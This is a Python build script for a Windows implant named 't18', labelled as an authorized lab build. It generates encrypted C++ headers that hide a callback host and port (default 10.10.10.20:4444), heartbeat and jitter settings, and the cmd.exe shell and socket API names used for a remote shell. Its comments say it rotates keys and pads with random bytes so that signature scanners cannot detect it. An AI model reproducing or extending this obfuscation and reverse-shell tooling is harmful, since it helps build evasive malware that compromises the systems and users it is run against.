#!/usr/bin/env python3
"""t18 artifact generator (authorized lab build).

Produces two machine-generated C++ headers:

  src/gen_blob.h     - config resource, LZSS-compressed then XOR-encrypted,
                       placed in a custom PE section (.t18cfg)
  src/gen_strings.h  - per-string XOR ciphertext + FNV-1a hashes for the
                       ntdll module name and the two loader exports

Every build gets fresh random keys, so static byte signatures do not carry
across builds. Re-run this script to rotate them.
"""
import argparse
import os
import random
import struct
import sys

SECTION_NAME = b".t18cfg"          # 7 chars + NUL = 8-byte PE section field
FNV_OFFSET = 2166136261
FNV_PRIME = 16777619


def fnv1a(data: bytes) -> int:
    h = FNV_OFFSET
    for b in data:
        h ^= b
        h = (h * FNV_PRIME) & 0xFFFFFFFF
    return h


# ---------------------------------------------------------------- LZSS ----
# Flags byte, LSB first: 1 = literal, 0 = 2-byte match back-reference.
# Match: b0 = offset low 8, b1 = (offset >> 8) & 0x0F | ((len - 3) << 4)
WINDOW = 4096
MIN_MATCH = 3
MAX_MATCH = 18


def lzss_compress(data: bytes) -> bytes:
    out = bytearray()
    i = 0
    n = len(data)
    while i < n:
        flag_pos = len(out)
        out.append(0)
        flags = 0
        for bit in range(8):
            if i >= n:
                break
            best_len, best_off = 0, 0
            start = max(0, i - WINDOW)
            for j in range(start, i):
                ln = 0
                while (ln < MAX_MATCH and i + ln < n
                       and data[j + ln] == data[i + ln]):
                    ln += 1
                if ln > best_len:
                    best_len, best_off = ln, i - j
                    if ln == MAX_MATCH:
                        break
            if best_len >= MIN_MATCH:
                off = best_off
                out.append(off & 0xFF)
                out.append(((off >> 8) & 0x0F) | ((best_len - MIN_MATCH) << 4))
                i += best_len
            else:
                flags |= (1 << bit)
                out.append(data[i])
                i += 1
        out[flag_pos] = flags
    return bytes(out)


def lzss_decompress(src: bytes, out_len: int) -> bytes:
    out = bytearray()
    pos = 0
    while len(out) < out_len:
        if pos >= len(src):
            raise ValueError("truncated LZSS stream")
        flags = src[pos]
        pos += 1
        for _ in range(8):
            if len(out) >= out_len:
                break
            if flags & 1:
                if pos >= len(src):
                    raise ValueError("truncated literal")
                out.append(src[pos])
                pos += 1
            else:
                if pos + 1 >= len(src):
                    raise ValueError("truncated match")
                b0, b1 = src[pos], src[pos + 1]
                pos += 2
                off = b0 | ((b1 & 0x0F) << 8)
                ln = (b1 >> 4) + MIN_MATCH
                if off == 0 or off > len(out):
                    raise ValueError("bad match offset")
                for _ in range(ln):
                    out.append(out[-off])
            flags >>= 1
    return bytes(out)


def xor_stream(data: bytes, key: int) -> bytes:
    kb = struct.pack("<I", key)
    return bytes(b ^ kb[i & 3] for i, b in enumerate(data))


def c_array(data: bytes, per_line=12, indent="    ") -> str:
    lines = []
    for i in range(0, len(data), per_line):
        chunk = data[i:i + per_line]
        lines.append(indent + ", ".join("0x%02x" % b for b in chunk) + ",")
    return "\n".join(lines)


# ------------------------------------------------------------- strings ----
# (enum name, plaintext). API names, DLL names, shell command line and the
# marker filenames all live here as ciphertext only.
STRINGS = [
    ("WS2_32", "ws2_32.dll"),
    ("KERNEL32", "kernel32.dll"),
    ("ADVAPI32", "advapi32.dll"),
    ("CMD_EXE", "cmd.exe"),
    ("CMD_LINE", "cmd.exe /Q /K"),
    ("KILL_FILE", "t18.kill"),
    ("LOG_FILE", "t18.log"),
    # kernel32
    ("CreateProcessA", "CreateProcessA"),
    ("CreatePipe", "CreatePipe"),
    ("ReadFile", "ReadFile"),
    ("WriteFile", "WriteFile"),
    ("CloseHandle", "CloseHandle"),
    ("PeekNamedPipe", "PeekNamedPipe"),
    ("TerminateProcess", "TerminateProcess"),
    ("GetExitCodeProcess", "GetExitCodeProcess"),
    ("GetFileAttributesA", "GetFileAttributesA"),
    ("GetTempPathA", "GetTempPathA"),
    ("GetComputerNameA", "GetComputerNameA"),
    ("GetUserNameA", "GetUserNameA"),
    ("GetCurrentProcessId", "GetCurrentProcessId"),
    ("Sleep", "Sleep"),
    ("GetTickCount", "GetTickCount"),
    ("ExitProcess", "ExitProcess"),
    ("GetCommandLineA", "GetCommandLineA"),
    ("CreateFileA", "CreateFileA"),
    ("SetHandleInformation", "SetHandleInformation"),
    ("WaitForSingleObject", "WaitForSingleObject"),
    # ws2_32
    ("WSAStartup", "WSAStartup"),
    ("WSAGetLastError", "WSAGetLastError"),
    ("socket", "socket"),
    ("connect", "connect"),
    ("send", "send"),
    ("recv", "recv"),
    ("closesocket", "closesocket"),
    ("select", "select"),
    ("inet_addr", "inet_addr"),
    ("ioctlsocket", "ioctlsocket"),
]


def build_config(host: str, port: int, hb_ms: int, rec_ms: int, jit_ms: int) -> bytes:
    hb = host.encode()
    # Fixed-size compressible build-note region. It exists so the custom
    # section carries a payload large enough for the LZSS stage to be more
    # than a token gesture; the agent ignores it after decompression.
    note_pattern = b"t18 authorized isolated-lab build; rotate keys per build; "
    note = (note_pattern * (1024 // len(note_pattern) + 1))[:1024]
    raw = bytearray()
    raw += struct.pack("<IHHIII", 0x54313843, 1, port, hb_ms, rec_ms, jit_ms)
    raw += struct.pack("<H", len(hb))
    raw += hb
    raw += struct.pack("<H", len(note))
    raw += note
    return bytes(raw)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="10.10.10.20")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--hb-ms", type=int, default=30000)
    ap.add_argument("--reconnect-ms", type=int, default=2000)
    ap.add_argument("--jitter-ms", type=int, default=500)
    ap.add_argument("--outdir", default="src")
    ap.add_argument("--seed", type=int, default=None)
    args = ap.parse_args()

    rng = random.Random(args.seed) if args.seed is not None else random.SystemRandom()

    raw = build_config(args.host, args.port, args.hb_ms,
                       args.reconnect_ms, args.jitter_ms)
    comp = lzss_compress(raw)
    assert lzss_decompress(comp, len(raw)) == raw, "LZSS roundtrip failed"

    blob_key = rng.getrandbits(32)
    payload = struct.pack("<I", len(raw)) + comp
    # Pad to one file-alignment unit with random bytes before encryption, so
    # the section raw data is uniformly high entropy (no zero tail for a
    # scanner to key on). The decompressor stops at raw_len and ignores this.
    pad_to = 512
    if len(payload) < pad_to:
        payload += bytes(rng.randrange(0, 256) for _ in range(pad_to - len(payload)))
    blob = xor_stream(payload, blob_key)

    os.makedirs(args.outdir, exist_ok=True)
    with open(os.path.join(args.outdir, "gen_blob.h"), "w") as f:
        f.write("// Generated by tools/gen_artifacts.py - do not edit.\n")
        f.write("#pragma once\n#include <stdint.h>\n\n")
        f.write("#define T18_BLOB_KEY 0x%08xU\n" % blob_key)
        f.write("#define T18_SECTION_HASH 0x%08xU\n" % fnv1a(SECTION_NAME + b"\x00"))
        f.write("#define T18_RAW_LEN %d\n" % len(raw))
        f.write("static const uint8_t T18_BLOB[] __attribute__((used, section(\".t18cfg\"))) = {\n")
        f.write(c_array(blob))
        f.write("\n};\n")

    # per-string keys
    keys = []
    lines = ["// Generated by tools/gen_artifacts.py - do not edit.",
             "#pragma once", "#include <stdint.h>", "",
             "#define T18_STR_MAX 96",
             "enum {"]
    for idx, (name, _) in enumerate(STRINGS):
        lines.append("    T18S_%s = %d," % (name, idx))
    lines.append("    T18S_COUNT = %d" % len(STRINGS))
    lines.append("};")
    lines.append("")
    lines.append("struct T18StrDef { const uint8_t *data; uint8_t len; uint8_t key; };")
    lines.append("")
    for idx, (name, text) in enumerate(STRINGS):
        key = rng.randrange(0, 256)
        keys.append(key)
        enc = bytes(ord(c) ^ key for c in text)
        lines.append("static const uint8_t T18_ENC_%s[] __attribute__((used)) = {" % name)
        lines.append(c_array(enc, per_line=16))
        lines.append("};")
    lines.append("")
    lines.append("static const T18StrDef T18_STRS[T18S_COUNT] = {")
    for idx, (name, text) in enumerate(STRINGS):
        lines.append("    { T18_ENC_%s, %d, 0x%02x }," % (name, len(text), keys[idx]))
    lines.append("};")
    lines.append("")
    lines.append("#define H_MOD_NTDLL 0x%08xU" % fnv1a(b"ntdll.dll"))
    lines.append("#define H_LDR_LOADDLL 0x%08xU" % fnv1a(b"LdrLoadDll"))
    lines.append("#define H_LDR_GETPROC 0x%08xU" % fnv1a(b"LdrGetProcedureAddress"))
    lines.append("")

    with open(os.path.join(args.outdir, "gen_strings.h"), "w") as f:
        f.write("\n".join(lines))

    ratio = len(comp) / len(raw) if raw else 0
    print("config: raw=%d comp=%d lzss_ratio=%.2f section_bytes=%d"
          % (len(raw), len(comp), ratio, len(blob)))
    print("strings: %d (each single-byte XOR, per-build key)" % len(STRINGS))
    print("blob key: 0x%08x  section hash: 0x%08x" % (blob_key, fnv1a(SECTION_NAME + b"\x00")))
    return 0


if __name__ == "__main__":
    sys.exit(main())
